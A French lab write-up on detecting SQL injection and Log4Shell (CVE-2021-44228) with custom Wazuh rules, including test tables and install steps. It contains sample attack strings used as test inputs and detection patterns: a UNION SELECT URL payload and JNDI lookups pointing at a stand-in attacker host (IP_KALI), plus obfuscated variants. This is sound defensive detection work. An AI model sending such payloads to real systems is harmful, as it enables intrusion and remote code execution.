# Détection de l'injection SQL et de Log4Shell (Wazuh)

Ce document décrit comment on détecte ces deux attaques web, et les étapes suivies. Contrairement au reverse shell, elles laissent une **signature dans les logs** (un motif reconnaissable dans l'URL ou le log applicatif), donc on les détecte par motif.

Règles concernées : **100201** (SQLi), **100203** et **100204** (Log4Shell), dans `infra/wazuh/local_rules.xml`. Installées sur le manager dans `/var/ossec/etc/rules/`.

---

## 1. Injection SQL (T1190)

### Le contexte

Wazuh a déjà **6 règles SQLi** d'origine, toutes dans `0245-web_rules.xml` : 31103, 31152, 31164, 31165, 31170, 31171. Problèmes : elles sont en **niveau 6-7** (une seule tentative passe pour peu grave), et leurs groupes sont **incohérents** (`sql_injection` pour 31103/31152, `sqlinjection` sans tiret bas pour les autres). On ajoute une règle pour remonter la gravité et afficher clairement l'IP de l'attaquant.

### Les étapes que j'ai suivies

1. **Chercher les règles existantes.** `grep` dans `/var/ossec/ruleset/rules/` et recherche « SQL injection » dans le dashboard : les 6 règles ci-dessus, plus 50100 (logs MySQL, hors sujet).
2. **Simuler une injection** avec `wazuh-logtest`, en collant une ligne de log d'accès web avec `UNION SELECT` dans l'URL. Observations :
   - le décodeur `web-accesslog` extrait `srcip` (**l'IP de l'attaquant**) et `url` ;
   - la règle qui se déclenche est **31106** « A web attack returned code 200 (success) » : Wazuh a vu le motif d'attaque ET la réponse HTTP 200, donc l'attaque est peut-être passée.
3. **Écrire la règle 100201.** Elle se greffe sur les règles SQLi et sur 31106, vérifie la présence d'un mot-clé SQL dans l'URL, remonte au **niveau 10**, et affiche l'IP et l'URL dans la description. Les deux noms de groupes sont regroupés sous `sql_injection`.
4. **Tester** avec `wazuh-logtest` (voir ci-dessous).

### Tests (18/11/2026, Wazuh 4.14.10)

| Ligne collée dans wazuh-logtest | Résultat attendu | Obtenu |
|---|---|---|
| `GET /rest/products/search?q=a'))%20UNION%20SELECT%201,2--` | règle **100201**, niveau 10, IP de l'attaquant dans la description | OK |
| `GET /rest/products/search?q=apple` (recherche normale) | pas de 100201 (31100, niveau 0) | OK |

### Limite

Une injection dans le **corps d'une requête POST** (le défi « Login Admin » de Juice Shop) n'apparaît **pas** dans un log d'accès, donc 100201 ne la voit pas. Ce cas relève de Security Onion. Préférer le défi « User Credentials », dont l'injection est dans l'URL.

---

## 2. Log4Shell — CVE-2021-44228 (T1190)

### Le contexte

Wazuh 4.14.10 n'a **aucune règle d'origine** pour Log4Shell (vérifié par `grep "jndi|log4j"` dans le ruleset et par recherche dans le dashboard : rien). Sans règle personnalisée, l'attaque passe totalement inaperçue. C'est un bon point pour le rapport.

L'attaque : on envoie à la victime une chaîne `${jndi:ldap://IP_KALI:1389/x}`. Log4j, en l'écrivant dans ses logs, l'interprète et se connecte à Kali.

### Les étapes que j'ai suivies

1. **Chercher** `jndi` / `log4j` dans le ruleset → aucune règle.
2. **Écrire deux règles**, car la chaîne peut arriver par deux chemins :
   - **100203** : charge JNDI dans un **log web** (se greffe sur 31100). Comme le décodeur web s'applique, on a l'**IP de l'attaquant**.
   - **100204** : charge JNDI dans **n'importe quel autre log** (ex. les logs d'Apache Solr). Pas d'IP source ici.
   Les deux couvrent la charge normale (`{jndi:`), encodée en URL (`%7Bjndi`) et camouflée (`${lower:j}ndi`, `${::-j}`...). Le `$` est omis dans le motif car il a un sens spécial pour Wazuh.
   Une troisième règle, **100205**, repère le schéma JNDI substitué (`ldap://`, `rmi://`...) laissé par Log4j quand la charge est déjà partiellement évaluée.
3. **Tester** avec `wazuh-logtest`.

### Tests (18/11/2026, Wazuh 4.14.10)

| Ligne collée dans wazuh-logtest | Résultat attendu |
|---|---|
| log web avec `%24%7Bjndi:ldap://...` | règle **100203** + IP source |
| log applicatif avec `${${lower:j}ndi:ldap://...}` | règle **100204** |
| requête Solr normale (`action=STATUS`) | ni 100203 ni 100204 |

La règle 100205 (schéma JNDI substitué) a été validée sur le rejeu Log4Shell contre la cible Solr (Vulhub, CVE-2021-44228) : la charge JNDI dans le log du conteneur déclenche 100204 (niveau 12) et 100205 (niveau 10).

### Limite

Les logs Solr ne contiennent pas l'IP de l'attaquant (100204 sans `srcip`). La connexion LDAP sortante vers l'attaquant relève de Security Onion.

---

## Installation (rappel)

Les règles 100201/100203/100204/100205 sont dans `infra/wazuh/local_rules.xml`.

```bash
sudo cp local_rules.xml /var/ossec/etc/rules/local_rules.xml
sudo /var/ossec/bin/wazuh-analysisd -t      # aucune ligne ERROR attendue
sudo systemctl restart wazuh-manager
```

## Pièges de syntaxe rencontrés

- Pour matcher `${jndi:`, écrire `{jndi:` sans le `$`.
- Une règle enfant (`if_sid`) se déclenche même si sa règle parente est au niveau 0.
